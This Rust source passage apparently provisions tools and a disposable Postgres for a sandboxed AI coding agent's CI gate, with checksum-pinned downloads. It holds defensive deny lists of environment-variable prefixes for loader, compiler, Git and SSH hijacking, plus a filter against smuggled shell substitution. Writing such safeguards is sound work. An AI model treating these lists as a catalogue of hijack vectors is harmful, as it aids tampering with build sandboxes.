//! Tools and services the backend's own gate (`cargo xtask ci-gate`) needs,
//! provisioned in the sandbox the way the repository's CI provisions them.
//!
//! The pinned versions and SHA-256s come from the CI workflow at the base
//! commit the worker recorded before the agent ran (`CARGO_*_VERSION` and
//! `CARGO_*_SHA256`, plus `CARGO_*_SHA256_AARCH64` for aarch64 sandboxes),
//! never from the worker, the pull request's head or the
//! clone's refs, which the agent can edit. Each download, and each
//! cached archive on every use, is refused unless its checksum matches. When
//! the workflow runs a Postgres service, a disposable container of the same
//! official or digest-pinned image is started under a name and host port of
//! its own and migrated before the gate runs. Where Docker is not usable, as
//! on RustGrid-hosted VMs (where Docker access would be root-equivalent for
//! the coding agent's user), the same major version of PostgreSQL is run
//! natively from the root-owned `/usr/lib/postgresql/<major>/bin` the VM's
//! bootstrap installs from PGDG, under a private directory, socket and
//! loopback port of its own.

use std::collections::HashMap;
use std::path::{Path, PathBuf};

/// The workflow the pins are read from.
pub(crate) const WORKFLOW: &str = ".github/workflows/ci-quality-gate.yml";
/// Preparation scripts cache tools here; never exposed to the gate itself.
pub(crate) const CACHE_ENV: &str = "RUSTGRID_GATE_TOOLS_CACHE";
/// Preparation scripts install tools here; a host-run gate gets it on `PATH`.
pub(crate) const BIN_ENV: &str = "RUSTGRID_GATE_TOOLS_BIN";
/// The line of [`PostgresPlan::start_command`]'s output that carries the port.
const PORT_MARKER: &str = "RUSTGRID_PG_PORT=";
/// The line of [`PostgresPlan::start_command`]'s output that names the server
/// it started: the Docker image, or the native server's `postgres --version`.
const SERVER_MARKER: &str = "RUSTGRID_PG_SERVER=";
/// Where Debian and Ubuntu's PostgreSQL packages (PGDG's included) install
/// each major version's binaries. Root-owned, unlike anything on the run
/// user's `PATH`, so only these binaries are ever run natively.
const NATIVE_POSTGRES_ROOT: &str = "/usr/lib/postgresql";
/// Largest workflow file the worker reads.
pub(crate) const MAX_WORKFLOW_BYTES: usize = 256 * 1024;
/// Exit code of an install script whose download did not match its checksum.
pub(crate) const CHECKSUM_MISMATCH_EXIT: i32 = 86;
/// Exit code of an install script with no checksum pinned for the sandbox's
/// architecture; its last line of output names the architecture and tool.
pub(crate) const NO_ARCH_PIN_EXIT: i32 = 87;
/// The architectures the workflow can pin, with the suffix of their
/// `<PREFIX>_SHA256` variable. `CARGO_*_SHA256` is the x86_64 build that
/// GitHub's runners use.
const ARCHITECTURES: [(&str, &str); 2] = [("x86_64", ""), ("aarch64", "_AARCH64")];
/// The gate runs the whole workspace twice (tests and coverage), so it needs
/// room for two build trees on top of the checkout.
pub(crate) const MIN_WORKSPACE_BYTES: u64 = 20 * 1024 * 1024 * 1024;
const POSTGRES_CONTAINER_PREFIX: &str = "rustgrid-gate-postgres";
/// The migrations directory when the workflow's `migrate run` names none.
const DEFAULT_MIGRATIONS: &str = "migrations";

/// What the backend's CI sets for the gate, so the worker's run behaves the
/// same and does not open more Postgres connections than CI does.
pub(crate) const CI_ENVIRONMENT: [(&str, &str); 3] = [
    ("NEXTEST_TEST_THREADS", "4"),
    ("NEXTEST_PROFILE", "ci"),
    ("TEST_DB_MAX_CONNECTIONS", "20"),
];

/// A prebuilt tool the CI workflow pins by version and SHA-256.
struct PrebuiltTool {
    name: &'static str,
    /// Prefix of the workflow's `<PREFIX>_VERSION` and `_SHA256`.
    key: &'static str,
    /// Release archive; `{version}` and `{target}` are filled in.
    url: &'static str,
    musl: bool,
    /// Built from crates.io with `cargo install --locked` at the pinned
    /// version when the workflow pins no build for the sandbox's
    /// architecture, the way CI installs sqlx-cli. cargo-machete publishes
    /// no aarch64 musl build.
    source_fallback: bool,
}

const PREBUILT_TOOLS: [PrebuiltTool; 4] = [
    PrebuiltTool {
        name: "cargo-nextest",
        key: "CARGO_NEXTEST",
        url: "https://github.com/nextest-rs/nextest/releases/download/cargo-nextest-{version}/cargo-nextest-{version}-{target}.tar.gz",
        musl: false,
        source_fallback: false,
    },
    PrebuiltTool {
        name: "cargo-llvm-cov",
        key: "CARGO_LLVM_COV",
        url: "https://github.com/taiki-e/cargo-llvm-cov/releases/download/v{version}/cargo-llvm-cov-{target}.tar.gz",
        musl: false,
        source_fallback: false,
    },
    PrebuiltTool {
        name: "cargo-deny",
        key: "CARGO_DENY",
        url: "https://github.com/EmbarkStudios/cargo-deny/releases/download/{version}/cargo-deny-{version}-{target}.tar.gz",
        musl: true,
        source_fallback: false,
    },
    PrebuiltTool {
        name: "cargo-machete",
        key: "CARGO_MACHETE",
        url: "https://github.com/bnjbvr/cargo-machete/releases/download/v{version}/cargo-machete-v{version}-{target}.tar.gz",
        musl: true,
        source_fallback: true,
    },
];

/// One tool to install, or why it cannot be.
#[derive(Clone, Debug, Eq, PartialEq)]
pub(crate) struct ToolInstall {
    pub name: &'static str,
    pub version: Option<String>,
    /// The install script, or the reason the workflow's pin is unusable.
    pub script: Result<String, String>,
    /// The script may build the tool from source, which takes longer.
    pub builds_from_source: bool,
}

/// The disposable Postgres the gate's tests use.
#[derive(Clone, Debug, Eq, PartialEq)]
pub(crate) struct PostgresPlan {
    pub image: String,
    /// The image tag's major version (`18` for `postgres:18.7-alpine@sha256:…`),
    /// which a native server must match; `None` when the tag names none.
    major: Option<u32>,
    /// [`NATIVE_POSTGRES_ROOT`]; tests point it at a server of their own.
    native_root: String,
    user: String,
    password: String,
    database: String,
}

/// A container name of its own for each run, so concurrent runs neither
/// replace nor share each other's database.
pub(crate) fn postgres_container() -> String {
    format!(
        "{POSTGRES_CONTAINER_PREFIX}-{}",
        uuid::Uuid::new_v4().simple()
    )
}

/// The host port Docker chose, from the marker line of
/// [`PostgresPlan::start_command`]'s output (`RUSTGRID_PG_PORT=127.0.0.1:49153`).
/// Anything else, such as `docker pull` progress, is ignored.
pub(crate) fn published_port(output: &str) -> Option<u16> {
    output
        .lines()
        .rev()
        .find_map(|line| line.trim().strip_prefix(PORT_MARKER))?
        .trim()
        .rsplit(':')
        .next()?
        .parse()
        .ok()
        .filter(|port| *port != 0)
}

/// The server [`PostgresPlan::start_command`] started, from its marker line.
pub(crate) fn started_server(output: &str) -> Option<String> {
    output
        .lines()
        .rev()
        .find_map(|line| line.trim().strip_prefix(SERVER_MARKER))
        .map(str::trim)
        .filter(|server| !server.is_empty())
        .map(|server| server.chars().take(200).collect())
}

/// The major version a `postgres` image's tag names: `18` for
/// `postgres:18.7-alpine@sha256:…`, `16` for `docker.io/library/postgres:16`.
fn image_major(image: &str) -> Option<u32> {
    let name = image.split('@').next().unwrap_or(image);
    let last = name.rsplit('/').next().unwrap_or(name);
    let tag = last.split_once(':')?.1;
    let digits = tag
        .chars()
        .take_while(char::is_ascii_digit)
        .collect::<String>();
    digits.parse().ok().filter(|major| *major > 0)
}

impl PostgresPlan {
    pub(crate) fn url(&self, port: u16) -> String {
        format!(
            "postgres://{}:{}@127.0.0.1:{port}/{}",
            self.user, self.password, self.database
        )
    }

    /// `TEST_DATABASE_URL`, `DATABASE_URL` and `TEST_DB_PER_PROCESS=1`, as CI sets them.
    pub(crate) fn environment(&self, port: u16) -> Vec<(String, String)> {
        let url = self.url(port);
        vec![
            ("TEST_DATABASE_URL".to_owned(), url.clone()),
            ("DATABASE_URL".to_owned(), url),
            ("TEST_DB_PER_PROCESS".to_owned(), "1".to_owned()),
        ]
    }

    /// Starts a fresh Postgres on a random loopback port, waits until it
    /// accepts connections and prints the server after [`SERVER_MARKER`] and
    /// the port after [`PORT_MARKER`].
    ///
    /// A usable Docker runs the pinned image in a container named
    /// `container`; `docker run`'s own output, such as the progress of
    /// pulling the image, is shown only when it fails. Without one, the
    /// image's major version runs natively from [`NATIVE_POSTGRES_ROOT`], as
    /// the user the command runs as, from a private (0700) directory named
    /// after `container`, listening on loopback TCP only (no Unix socket)
    /// with a password. When neither is available, the script says why.
    pub(crate) fn start_command(&self, container: &str) -> String {
        let Self {
            image,
            user,
            password,
            database,
            ..
        } = self;
        let docker = format!(
            "docker_postgres() {{\n\
             docker rm -f {container} >/dev/null 2>&1 || true\n\
             log=\"$(mktemp)\"\n\
             if ! docker run -d --name {container} -e POSTGRES_USER={user} -e POSTGRES_PASSWORD={password} -e POSTGRES_DB={database} -p 127.0.0.1::5432 {image} >/dev/null 2>\"$log\"; then cat \"$log\" >&2; rm -f \"$log\"; exit 1; fi\n\
             rm -f \"$log\"\n\
             for _ in $(seq 1 60); do\n\
             \x20 if docker exec {container} pg_isready -h 127.0.0.1 -U {user} -d {database} >/dev/null 2>&1; then echo \"{SERVER_MARKER}docker {image}\"; echo \"{PORT_MARKER}$(docker port {container} 5432/tcp | head -n 1)\"; exit 0; fi\n\
             \x20 sleep 1\n\
             done\n\
             echo 'Postgres did not accept connections within 60 seconds' >&2\n\
             exit 1\n\
             }}\n"
        );
        let Some(major) = self.major else {
            return format!(
                "set -eu\n{docker}\
                 if command -v docker >/dev/null 2>&1; then docker_postgres; fi\n\
                 echo 'Docker is not installed, and {image} names no major version to run natively' >&2\n\
                 exit 1\n"
            );
        };
        let bin = format!("{}/{major}/bin", self.native_root);
        let create_database = if database == "postgres" {
            String::new()
        } else {
            format!(
                "\x20   if ! PGPASSWORD={password} \"$bin/createdb\" -h 127.0.0.1 -p \"$port\" -U {user} {database} 2>\"$dir/createdb.log\"; then cat \"$dir/createdb.log\" >&2; exit 1; fi\n"
            )
        };
        format!(
            "set -eu\n{docker}\
             native_postgres() {{\n\
             bin={bin}\n\
             # A valid locale: macOS's postmaster refuses to start without one.\n\
             export LC_ALL=C\n\
             version=\"$(\"$bin/postgres\" --version)\"\n\
             case \"$version\" in *\"(PostgreSQL) {major}.\"*|*\"(PostgreSQL) {major} \"*) ;; *) echo \"$bin/postgres is $version, not PostgreSQL {major}\" >&2; exit 1;; esac\n\
             dir=\"${{TMPDIR:-/tmp}}/{container}\"\n\
             mkdir -m 700 \"$dir\"\n\
             printf '%s\\n' '{password}' > \"$dir/password\"\n\
             if ! \"$bin/initdb\" -D \"$dir/data\" -U {user} --pwfile=\"$dir/password\" --auth=scram-sha-256 --encoding=UTF8 --locale=C >\"$dir/initdb.log\" 2>&1; then rm -f \"$dir/password\"; tail -n 5 \"$dir/initdb.log\" >&2; exit 1; fi\n\
             rm -f \"$dir/password\"\n\
             printf \"listen_addresses = '127.0.0.1'\\nunix_socket_directories = ''\\n\" >> \"$dir/data/postgresql.conf\"\n\
             for _ in $(seq 1 20); do\n\
             \x20 port=$((49152 + $(od -An -N2 -tu2 /dev/urandom | tr -d ' ') % 16384))\n\
             \x20 : > \"$dir/server.log\"\n\
             \x20 if \"$bin/pg_ctl\" -D \"$dir/data\" -l \"$dir/server.log\" -w -t 60 -o \"-p $port\" start >/dev/null 2>&1; then\n\
             {create_database}\
             \x20   echo \"{SERVER_MARKER}$version\"; echo \"{PORT_MARKER}127.0.0.1:$port\"; exit 0\n\
             \x20 fi\n\
             \x20 # Another port only when this one was taken.\n\
             \x20 grep -q 'already in use' \"$dir/server.log\" || break\n\
             done\n\
             echo \"PostgreSQL {major} did not start: $(grep -m 1 -E 'FATAL|PANIC' \"$dir/server.log\" || tail -n 1 \"$dir/server.log\")\" >&2\n\
             exit 1\n\
             }}\n\
             if command -v docker >/dev/null 2>&1 && docker info >/dev/null 2>&1; then docker_postgres; fi\n\
             if [ -x {bin}/pg_ctl ]; then native_postgres; fi\n\
             if command -v docker >/dev/null 2>&1; then docker_postgres; fi\n\
             echo 'neither Docker nor PostgreSQL {major} ({bin}) is installed' >&2\n\
             exit 1\n"
        )
    }

    /// Removes what [`Self::start_command`] started under `container`: the
    /// container, or the native server and its directory.
    pub(crate) fn stop_command(&self, container: &str) -> String {
        let docker = format!("docker rm -f {container} >/dev/null 2>&1 || true");
        match self.major {
            None => docker,
            Some(major) => format!(
                "{docker}\n\
                 dir=\"${{TMPDIR:-/tmp}}/{container}\"\n\
                 if [ -d \"$dir/data\" ]; then {root}/{major}/bin/pg_ctl -D \"$dir/data\" -m immediate -w stop >/dev/null 2>&1 || true; fi\n\
                 rm -rf \"$dir\"\n",
                root = self.native_root
            ),
        }
    }
}

/// Everything the gate needs, read from the repository's CI workflow.
#[derive(Clone, Debug, Eq, PartialEq)]
pub(crate) struct GatePlan {
    /// Rustup components the workflow's toolchain step adds (its
    /// `components:`), such as `llvm-tools-preview`, which `cargo llvm-cov`
    /// needs and otherwise asks to install.
    pub rust_components: Vec<String>,
    pub tools: Vec<ToolInstall>,
    /// `None` when CI runs no Postgres service; `Err` when its pin is unusable.
    pub postgres: Option<Result<PostgresPlan, String>>,
    /// The migrations directory to run before the gate, when it exists:
    /// the workflow's `migrate run --source`, or `migrations`.
    pub migrations: Option<String>,
    /// The workflow's top-level `env:` as the gate applies it, the way CI
    /// gives it to every job (see [`workflow_environment`]).
    pub workflow_environment: Vec<(String, String)>,
}

/// Variables the worker sets for the gate itself: the disposable Postgres's
/// URLs, its own target directory, and the nextest settings.
const WORKER_OWNED: [&str; 7] = [
    "DATABASE_URL",
    "TEST_DATABASE_URL",
    "TEST_DB_PER_PROCESS",
    "CARGO_TARGET_DIR",
    "CARGO_TERM_COLOR",
    "NEXTEST_PROFILE",
    "NEXTEST_TEST_THREADS",
];

/// Whether a workflow variable may reach the gate. Variables that choose
/// which programs run or where they come from (the search path, the dynamic
/// loader, the compiler, linker, runner and wrapper, toolchains, registries,
/// Git and GitHub settings) are never taken from the workflow, nor are the
/// ones the worker sets itself.
fn is_forwarded(name: &str) -> bool {
    const DENIED: [&str; 7] = [
        "PATH",
        "HOME",
        "SHELL",
        "USER",
        "TMPDIR",
        "CARGO",
        "CARGO_HOME",
    ];
    const DENIED_PREFIXES: [&str; 10] = [
        "LD_",
        "DYLD_",
        "RUSTUP_",
        "GIT_",
        "GITHUB_",
        "SSH_",
        "CARGO_TARGET_",
        "CARGO_REGISTR",
        "CARGO_NET_",
        "CARGO_HTTP_",
    ];
    const DENIED_PARTS: [&str; 5] = ["RUSTFLAGS", "RUSTC", "LINKER", "RUNNER", "WRAPPER"];
    !name.is_empty()
        && name
            .chars()
            .all(|c| c.is_ascii_uppercase() || c.is_ascii_digit() || c == '_')
        && !WORKER_OWNED.contains(&name)
        && !DENIED.contains(&name)
        && !DENIED_PREFIXES
            .iter()
            .any(|prefix| name.starts_with(prefix))
        && !DENIED_PARTS.iter().any(|part| name.contains(part))
}

/// A literal value: no GitHub expression, shell substitution or line break,
/// since the gate receives it as is.
fn is_literal(value: &str) -> bool {
    !value.is_empty()
        && value.len() <= 1024
        && !value.contains("${{")
        && !value.contains("$(")
        && !value.contains('`')
        && !value.contains('\n')
}

/// The workflow's top-level `env:` entries that [`is_forwarded`] allows with
/// [`is_literal`] values. CI gives these to every job: the backend's tests,
/// for example, need its `HTTP_BODY_LIMIT_BYTES` (the server's default is
/// 1 KiB) and its debug-info settings (full debug symbols make linking the
/// test binaries run out of memory).
fn workflow_environment(workflow: &str) -> Vec<(String, String)> {
    let mut environment = Vec::new();
    let mut in_env = false;
    for line in workflow.lines() {
        if !in_env {
            in_env = line.trim_end() == "env:";
            continue;
        }
        let entry = line.trim();
        if entry.is_empty() || entry.starts_with('#') {
            continue;
        }
        if !line.starts_with(' ') {
            break;
        }
        // Only the block's own entries, not anything nested under one.
        if line.starts_with("   ") {
            continue;
        }
        let Some((name, value)) = entry.split_once(':') else {
            continue;
        };
        let name = name.trim();
        let value = value.split(" #").next().unwrap_or_default().trim();
        let value = value.trim_matches(|c| c == '"' || c == '\'');
        if is_forwarded(name) && is_literal(value) {
            environment.push((name.to_owned(), value.to_owned()));
        }
    }
    environment
}

impl GatePlan {
    /// The plan for a repository whose gate is `cargo xtask ci-gate`, from
    /// `workflow`, the base commit's CI workflow the worker copied out of the
    /// clone before the agent ran, so nothing the agent writes to the clone
    /// (refs, `git replace`, forged objects) chooses the pins.
    pub(crate) fn read(root: &Path, workflow: &str) -> Self {
        let mut plan = Self::parse(workflow);
        plan.migrations = plan
            .migrations
            .filter(|source| is_directory(&root.join(source)));
        plan
    }

    /// The plan a workflow describes; `migrations` names the directory
    /// whether or not it exists.
    pub(crate) fn parse(workflow: &str) -> Self {
        let values = workflow_values(workflow);
        let mut tools = PREBUILT_TOOLS
            .iter()
            .map(|tool| prebuilt_install(tool, &values))
            .collect::<Vec<_>>();
        tools.push(sqlx_install(workflow, &values));
        Self {
            rust_components: rust_components(workflow),
            tools,
            postgres: postgres_image(workflow).map(|image| postgres_plan(image, &values)),
            migrations: migrations_source(workflow),
            workflow_environment: workflow_environment(workflow),
        }
    }
}

impl GatePlan {
    /// Adds [`Self::rust_components`] to the toolchain the repository's
    /// `rust-toolchain.toml` selects, so the script runs in the checkout.
    pub(crate) fn rust_components_script(&self) -> Option<String> {
        (!self.rust_components.is_empty()).then(|| {
            shlex::try_join(
                ["rustup", "component", "add"]
                    .into_iter()
                    .chain(self.rust_components.iter().map(String::as_str)),
            )
            .expect("component names contain no NUL bytes")
        })
    }
}

/// The components every `components:` entry of the workflow names, comma or
/// space separated, in order and once each. Only plain names (lowercase
/// letters, digits and dashes) are taken, so nothing else reaches the shell.
fn rust_components(workflow: &str) -> Vec<String> {
    let mut components: Vec<String> = Vec::new();
    for line in workflow.lines() {
        let Some(value) = line.trim().strip_prefix("components:") else {
            continue;
        };
        let value = value.split(" #").next().unwrap_or_default();
        for name in value
            .split(|c: char| c == ',' || c.is_whitespace())
            .map(|name| name.trim_matches(|c| c == '"' || c == '\''))
        {
            let plain = !name.is_empty()
                && name.len() <= 64
                && name
                    .chars()
                    .all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == '-');
            if plain && !components.iter().any(|known| known == name) {
                components.push(name.to_owned());
            }
        }
    }
    components
}

/// A real directory, not a symlink to one.
fn is_directory(path: &Path) -> bool {
    std::fs::symlink_metadata(path).is_ok_and(|metadata| metadata.is_dir())
}

/// The `--source` of the workflow's `migrate run`, or `migrations`; `None`
/// when the source is not a plain path inside the repository.
fn migrations_source(workflow: &str) -> Option<String> {
    let source = workflow
        .lines()
        .filter(|line| line.contains("migrate run"))
        .find_map(|line| {
            let rest = line.split("--source").nth(1)?;
            let rest = rest.trim_start_matches('=').trim_start();
            let value = rest.split_whitespace().next()?;
            Some(value.trim_matches(|c| c == '"' || c == '\'').to_owned())
        })
        .unwrap_or_else(|| DEFAULT_MIGRATIONS.to_owned());
    let source = source.trim_end_matches('/');
    let safe = !source.is_empty()
        && !source.starts_with('/')
        && source
            .split('/')
            .all(|part| !part.is_empty() && part != "." && part != "..")
        && source
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '-' | '_' | '/'));
    safe.then(|| source.to_owned())
}

/// `KEY: value` pairs anywhere in the workflow; the first occurrence wins.
fn workflow_values(workflow: &str) -> HashMap<String, String> {
    let mut values = HashMap::new();
    for line in workflow.lines() {
        let line = line.trim().trim_start_matches("- ");
        let Some((key, value)) = line.split_once(':') else {
            continue;
        };
        let key = key.trim();
        if key.is_empty()
            || !key
                .chars()
                .all(|c| c.is_ascii_uppercase() || c.is_ascii_digit() || c == '_')
        {
            continue;
        }
        let value = value.split(" #").next().unwrap_or_default().trim();
        let value = value.trim_matches(|c| c == '"' || c == '\'');
        values
            .entry(key.to_owned())
            .or_insert_with(|| value.to_owned());
    }
    values
}

/// The checksum pinned for each architecture in [`ARCHITECTURES`] that the
/// workflow pins, or why one of them is unusable.
fn architecture_pins(
    key: &str,
    values: &HashMap<String, String>,
) -> Result<Vec<(&'static str, String)>, String> {
    let mut pins = Vec::new();
    for (arch, suffix) in ARCHITECTURES {
        let name = format!("{key}_SHA256{suffix}");
        match values.get(&name) {
            None => {}
            Some(sha256) if is_sha256(sha256) => pins.push((arch, sha256.to_ascii_lowercase())),
            Some(_) => return Err(format!("{WORKFLOW} pins an unusable {name}")),
        }
    }
    Ok(pins)
}

/// The architecture `uname -m` reports, as release targets name it.
fn normalized_arch(machine: &str) -> &str {
    match machine {
        "amd64" => "x86_64",
        "arm64" => "aarch64",
        other => other,
    }
}

/// The checksum pinned for `machine`, or why there is none.
fn pin_for_arch<'a>(
    name: &str,
    pins: &'a [(&'static str, String)],
    machine: &str,
) -> Result<&'a str, String> {
    let arch = normalized_arch(machine);
    pins.iter()
        .find(|(pinned, _)| *pinned == arch)
        .map(|(_, sha256)| sha256.as_str())
        .ok_or_else(|| no_pin_message(arch, name))
}

fn no_pin_message(arch: &str, name: &str) -> String {
    format!("no {arch} checksum pinned for {name} in {WORKFLOW}")
}

fn prebuilt_install(tool: &PrebuiltTool, values: &HashMap<String, String>) -> ToolInstall {
    let version = values.get(&format!("{}_VERSION", tool.key)).cloned();
    let sha256 = values.get(&format!("{}_SHA256", tool.key));
    let pins = architecture_pins(tool.key, values);
    let script = match (&version, sha256) {
        (None, _) | (_, None) => Err(format!(
            "{WORKFLOW} does not pin {}_VERSION and {}_SHA256",
            tool.key, tool.key
        )),
        (Some(version), _) if !is_safe_version(version) => {
            Err(format!("{WORKFLOW} pins an unusable {}_VERSION", tool.key))
        }
        // Downloads come only from each tool's own release page.
        (Some(version), Some(_)) => pins.map(|pins| {
            let source = tool
                .source_fallback
                .then(|| source_build(tool.name, version));
            prebuilt_script(
                tool.name,
                version,
                &pins,
                tool.url,
                tool.musl,
                source.as_deref(),
            )
        }),
    };
    ToolInstall {
        name: tool.name,
        version,
        script,
        builds_from_source: tool.source_fallback,
    }
}

fn cache_line(name: &str, key: &str) -> String {
    format!(
        "cache=\"${{{CACHE_ENV}:-$HOME/.cache/rustgrid-gate-tools}}/{name}/{key}\"\n\
         bin=\"${{{BIN_ENV}:-${{CARGO_HOME:-$HOME/.cargo}}/bin}}\"\n\
         mkdir -p \"$bin\"\n"
    )
}

/// Picks the build and checksum for the sandbox's architecture from `pins`
/// (running `source` instead when it has none and the tool can be built,
/// otherwise exiting with [`NO_ARCH_PIN_EXIT`]), then downloads,
/// verifies and caches one release archive, and puts its binary in
/// the run's tool `bin` directory ([`BIN_ENV`], or Cargo's in a sandbox). The cached archive is verified again on every use, and
/// a cache that no longer matches is downloaded again. A download that does
/// not match exits with [`CHECKSUM_MISMATCH_EXIT`].
fn prebuilt_script(
    name: &str,
    version: &str,
    pins: &[(&'static str, String)],
    url: &str,
    musl: bool,
    source: Option<&str>,
) -> String {
    let no_pin = match source {
        Some(source) => format!("\x20 {source}\n\x20 exit 0\n"),
        None => format!(
            "\x20 echo \"{}\" >&2\n\x20 exit {NO_ARCH_PIN_EXIT}\n",
            no_pin_message("$arch", name)
        ),
    };
    let libc = if musl { "musl" } else { "gnu" };
    let url = url
        .replace("{version}", version)
        .replace("{target}", "${target}");
    let cases = ARCHITECTURES
        .iter()
        .filter_map(|(arch, _)| {
            let sha256 = pin_for_arch(name, pins, arch).ok()?;
            Some(format!("\x20 {arch}) sha256={sha256} ;;\n"))
        })
        .collect::<String>();
    let sha256 = "$sha256";
    format!(
        "set -eu\n\
         arch=\"$(uname -m)\"\n\
         case \"$arch\" in amd64) arch=x86_64 ;; arm64) arch=aarch64 ;; esac\n\
         sha256=\n\
         case \"$arch\" in\n\
         {cases}\
         esac\n\
         if [ -z \"$sha256\" ]; then\n\
         {no_pin}\
         fi\n\
         short=\"$(printf '%s' \"$sha256\" | cut -c 1-12)\"\n\
         {cache}\
         sha() {{ (sha256sum \"$1\" 2>/dev/null || shasum -a 256 \"$1\") | cut -d ' ' -f 1; }}\n\
         tmp=\"$(mktemp -d)\"\n\
         trap 'rm -rf \"$tmp\"' EXIT\n\
         if [ -f \"$cache/archive\" ] && [ \"$(sha \"$cache/archive\")\" = \"{sha256}\" ]; then\n\
         \x20 cp \"$cache/archive\" \"$tmp/archive\"\n\
         else\n\
         \x20 target=\"$arch-unknown-linux-{libc}\"\n\
         \x20 curl --proto '=https' --tlsv1.2 -fsSL --retry 3 -o \"$tmp/archive\" \"{url}\"\n\
         \x20 actual=\"$(sha \"$tmp/archive\")\"\n\
         \x20 if [ \"$actual\" != \"{sha256}\" ]; then\n\
         \x20   echo \"{name} {version}: SHA-256 $actual does not match {sha256} from {WORKFLOW}\" >&2\n\
         \x20   exit {CHECKSUM_MISMATCH_EXIT}\n\
         \x20 fi\n\
         \x20 mkdir -p \"$cache\" && cp \"$tmp/archive\" \"$cache/archive.$$\" && mv \"$cache/archive.$$\" \"$cache/archive\" || true\n\
         fi\n\
         [ \"$(sha \"$tmp/archive\")\" = \"{sha256}\" ] || exit {CHECKSUM_MISMATCH_EXIT}\n\
         mkdir -p \"$tmp/x\"\n\
         tar -xzf \"$tmp/archive\" -C \"$tmp/x\"\n\
         found=\"$(find \"$tmp/x\" -type f -name {name} | head -n 1)\"\n\
         [ -n \"$found\" ] || {{ echo \"{name} is missing from its release archive\" >&2; exit 1; }}\n\
         cp \"$found\" \"$bin/{name}.$$\" && chmod 755 \"$bin/{name}.$$\" && mv \"$bin/{name}.$$\" \"$bin/{name}\"\n",
        cache = cache_line(name, &format!("{version}-$short")),
    )
}

/// One shell line that builds `name` from crates.io at `version` with
/// `cargo install --locked`, outside the repository, and caches the binary
/// with its SHA-256 under the version and architecture. The cached copy is
/// used only while it still matches that SHA-256, so it is built once.
fn source_build(name: &str, version: &str) -> String {
    format!(
        "{{ {cache}\
         sha() {{ (sha256sum \"$1\" 2>/dev/null || shasum -a 256 \"$1\") | cut -d ' ' -f 1; }}\n\
         tmp=\"$(mktemp -d)\"\n\
         trap 'rm -rf \"$tmp\"' EXIT\n\
         if [ -f \"$cache/sha256\" ] && cp \"$cache/bin/{name}\" \"$tmp/{name}\" 2>/dev/null \\\n\
         \x20 && [ \"$(sha \"$tmp/{name}\")\" = \"$(cat \"$cache/sha256\")\" ]; then\n\
         \x20 :\n\
         else\n\
         \x20 echo \"no $arch build of {name} {version} is pinned in {WORKFLOW}; building it from source\" >&2\n\
         \x20 # Outside the repository, so its .cargo/config.toml does not apply.\n\
         \x20 (cd \"$tmp\" && cargo install {name} --locked --version {version} --root \"$tmp/build\")\n\
         \x20 cp \"$tmp/build/bin/{name}\" \"$tmp/{name}\"\n\
         \x20 {{ rm -rf \"$cache.$$\" && mkdir -p \"$cache.$$/bin\" && cp \"$tmp/{name}\" \"$cache.$$/bin/\" \\\n\
         \x20   && sha \"$tmp/{name}\" > \"$cache.$$/sha256\" && rm -rf \"$cache\" && mv \"$cache.$$\" \"$cache\"; }} || rm -rf \"$cache.$$\"\n\
         fi\n\
         cp \"$tmp/{name}\" \"$bin/{name}.$$\" && chmod 755 \"$bin/{name}.$$\" && mv \"$bin/{name}.$$\" \"$bin/{name}\"; }}",
        cache = cache_line(name, &format!("{version}-$arch-source")),
    )
}

/// `sqlx-cli` at the version CI installs. CI builds it from crates.io with
/// `cargo install --locked`, so the worker does the same. The cache records
/// the SHA-256s of the binaries it built, and a copy is used only when it
/// still matches them.
fn sqlx_install(workflow: &str, values: &HashMap<String, String>) -> ToolInstall {
    let version = values
        .get("SQLX_CLI_VERSION")
        .cloned()
        .or_else(|| sqlx_version_from_install(workflow, values));
    let script = match &version {
        None => Err(format!(
            "{WORKFLOW} does not say which sqlx-cli version it installs"
        )),
        Some(version) if !is_safe_version(version) => {
            Err(format!("{WORKFLOW} pins an unusable sqlx-cli version"))
        }
        Some(version) => Ok(format!(
            "set -eu\n\
             {cache}\
             sha() {{ (sha256sum \"$1\" 2>/dev/null || shasum -a 256 \"$1\") | cut -d ' ' -f 1; }}\n\
             hashes() {{ echo \"$(sha \"$1/sqlx\") $(sha \"$1/cargo-sqlx\")\"; }}\n\
             tmp=\"$(mktemp -d)\"\n\
             trap 'rm -rf \"$tmp\"' EXIT\n\
             mkdir -p \"$tmp/bin\"\n\
             if [ -f \"$cache/sha256\" ] && cp \"$cache/bin/sqlx\" \"$cache/bin/cargo-sqlx\" \"$tmp/bin/\" 2>/dev/null \\\n\
             \x20 && [ \"$(hashes \"$tmp/bin\")\" = \"$(cat \"$cache/sha256\")\" ]; then\n\
             \x20 :\n\
             else\n\
             \x20 # Outside the repository, so its .cargo/config.toml does not apply.\n\
             \x20 (cd \"$tmp\" && cargo install sqlx-cli --locked --version {version} --no-default-features --features rustls,postgres --root \"$tmp/build\")\n\
             \x20 cp \"$tmp/build/bin/sqlx\" \"$tmp/build/bin/cargo-sqlx\" \"$tmp/bin/\"\n\
             \x20 {{ rm -rf \"$cache.$$\" && mkdir -p \"$cache.$$/bin\" && cp \"$tmp/bin/sqlx\" \"$tmp/bin/cargo-sqlx\" \"$cache.$$/bin/\" \\\n\
             \x20   && hashes \"$tmp/bin\" > \"$cache.$$/sha256\" && rm -rf \"$cache\" && mv \"$cache.$$\" \"$cache\"; }} || rm -rf \"$cache.$$\"\n\
             fi\n\
             for tool in sqlx cargo-sqlx; do\n\
             \x20 cp \"$tmp/bin/$tool\" \"$bin/$tool.$$\" && chmod 755 \"$bin/$tool.$$\" && mv \"$bin/$tool.$$\" \"$bin/$tool\"\n\
             done\n",
            cache = cache_line("sqlx-cli", version),
        )),
    };
    ToolInstall {
        name: "sqlx-cli",
        version,
        script,
        builds_from_source: true,
    }
}

/// The version on CI's `cargo install sqlx-cli` line: `sqlx-cli@X`,
/// `--version X`, `--version=X`, or `${{ env.NAME }}` referring to one of those.
fn sqlx_version_from_install(workflow: &str, values: &HashMap<String, String>) -> Option<String> {
    let line = workflow
        .lines()
        .find(|line| line.contains("cargo install") && line.contains("sqlx-cli"))?;
    let raw = if let Some(rest) = line.split("sqlx-cli@").nth(1) {
        rest.split_whitespace().next()?.to_owned()
    } else {
        let rest = line.split("--version").nth(1)?;
        let rest = rest.trim_start_matches('=').trim_start();
        if rest.starts_with("${{") {
            rest.split("}}").next()?.to_owned() + "}}"
        } else {
            rest.split_whitespace().next()?.to_owned()
        }
    };
    let raw = raw.trim_matches(|c| c == '"' || c == '\'');
    match raw
        .strip_prefix("${{")
